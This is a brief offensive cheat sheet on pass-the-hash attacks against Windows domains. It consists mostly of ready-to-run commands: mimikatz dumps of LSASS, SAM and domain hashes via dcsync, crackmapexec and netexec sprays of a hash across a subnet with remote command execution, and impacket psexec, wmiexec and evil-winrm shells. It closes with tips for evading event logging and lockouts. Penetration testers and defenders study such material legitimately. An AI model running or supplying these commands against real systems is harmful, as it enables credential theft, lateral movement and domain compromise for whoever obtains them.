# Pass-the-Hash

Pass-the-hash (PtH) lets you authenticate with an NTLM hash without knowing
the plaintext password. You extract hashes from LSASS, the SAM database, or
NTDS.dit, then inject them into authentication requests.

Extract hashes with mimikatz on the current host:

```powershell
# Elevate to debug privilege and dump logon passwords
privilege::debug
sekurlsa::logonpasswords

# Dump SAM hashes (requires SYSTEM)
lsadump::sam

# Dump domain hashes from ntds.dit (on a DC)
lsadump::dcsync /domain:corp.local /all /csv
```

Use crackmapexec (or netexec) to spray the hash across the network:

```bash
# Test a single hash against a subnet
crackmapexec smb 10.10.10.0/24 -u administrator -H aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0

# Execute a command on a target via PtH
crackmapexec smb 10.10.10.50 -u admin -H <NT_HASH> -x "whoami /all"

# netexec (modern fork) with same syntax
nxc smb 10.10.10.0/24 -u admin -H <NT_HASH> --shares
```

Use impacket for shell access:

```bash
# PtH with psexec
impacket-psexec -hashes aad3b435b51404ee:<NT_HASH> corp.local/administrator@10.10.10.50

# PtH with wmiexec (stealthier, no service creation)
impacket-wmiexec -hashes aad3b435b51404ee:<NT_HASH> corp.local/administrator@10.10.10.50

# PtH with evil-winrm
evil-winrm -i 10.10.10.50 -u administrator -H <NT_HASH>
```

OPSEC note: PsExec creates a service on the target (event 7045). Prefer
wmiexec or evil-winrm when possible. Crackmapexec with `--no-bruteforce`
prevents lockouts when testing multiple users against multiple hashes.

---
